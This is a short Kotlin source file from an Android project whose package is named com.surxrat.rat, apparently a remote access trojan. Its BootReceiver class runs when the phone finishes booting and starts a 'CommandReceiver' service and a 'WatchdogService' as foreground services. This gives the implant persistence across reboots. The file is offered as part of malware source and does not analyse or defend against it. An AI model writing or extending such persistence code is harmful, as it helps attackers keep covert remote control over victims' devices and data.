package com.surxrat.rat

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, i: Intent) {
        if (i.action == Intent.ACTION_BOOT_COMPLETED) {
            val svc = Intent(ctx, CommandReceiver::class.java)
            if (Build.VERSION.SDK_INT >= 26) ctx.startForegroundService(svc) else ctx.startService(svc)
            val wd = Intent(ctx, WatchdogService::class.java)
            if (Build.VERSION.SDK_INT >= 26) ctx.startForegroundService(wd) else ctx.startService(wd)
        }
    }
}